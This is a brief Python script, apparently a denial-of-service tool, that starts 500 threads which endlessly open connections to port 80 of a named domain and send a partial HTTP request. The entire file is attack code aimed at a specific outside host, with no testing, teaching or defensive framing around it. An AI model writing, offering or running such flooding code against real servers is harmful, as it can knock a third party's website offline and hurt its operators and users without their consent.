import socket 
import threading 

target = 'torongei.com'
port = 80

def attack():
    while True:
        try:
           s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
           s.connect((target, port))
           s.sendto(b'GET / HTTP/1.1\r\n', (target, port))
           s.close()
        except:
          pass

for i in range(500):
    thread = threading.Thread(target=attack)
    thread.start()

